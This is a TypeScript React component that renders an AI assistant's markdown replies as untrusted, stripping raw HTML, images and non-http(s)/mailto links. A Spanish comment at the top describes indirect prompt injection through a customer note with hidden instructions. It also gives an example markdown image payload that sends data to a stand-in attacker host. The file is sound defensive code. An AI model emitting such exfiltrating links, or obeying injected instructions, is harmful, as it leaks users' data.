import Markdown, { type Components } from 'react-markdown'
import remarkGfm from 'remark-gfm'

/**
 * Markdown para respuestas del asistente de IA, tratadas como contenido NO confiable:
 * un dato manipulado (por ejemplo, una nota de cliente con instrucciones ocultas)
 * podría inducir al modelo a devolver contenido malicioso (inyección de prompt indirecta).
 *
 * - skipHtml: el HTML crudo se descarta, nunca se interpreta.
 * - Sin imágenes: un ![](https://atacante/?d=datos) filtraría datos al cargarse solo.
 * - Solo enlaces http(s) y mailto; javascript:, data: y similares se eliminan.
 * - Los enlaces abren en otra pestaña sin referrer ni acceso a window.opener.
 */
const allowedProtocol = /^(https?:|mailto:)/i

function safeUrl(url: string): string {
  return allowedProtocol.test(url.trim()) ? url : ''
}

const components: Components = {
  a: ({ href, children }) =>
    href ? (
      <a href={href} target="_blank" rel="noopener noreferrer nofollow">
        {children}
      </a>
    ) : (
      <>{children}</>
    ),
}

export function SafeMarkdown({ children }: { children: string }) {
  return (
    <Markdown
      remarkPlugins={[remarkGfm]}
      skipHtml
      disallowedElements={['img', 'iframe', 'script', 'style', 'object', 'embed', 'form', 'input']}
      unwrapDisallowed
      urlTransform={safeUrl}
      components={components}
    >
      {children}
    </Markdown>
  )
}
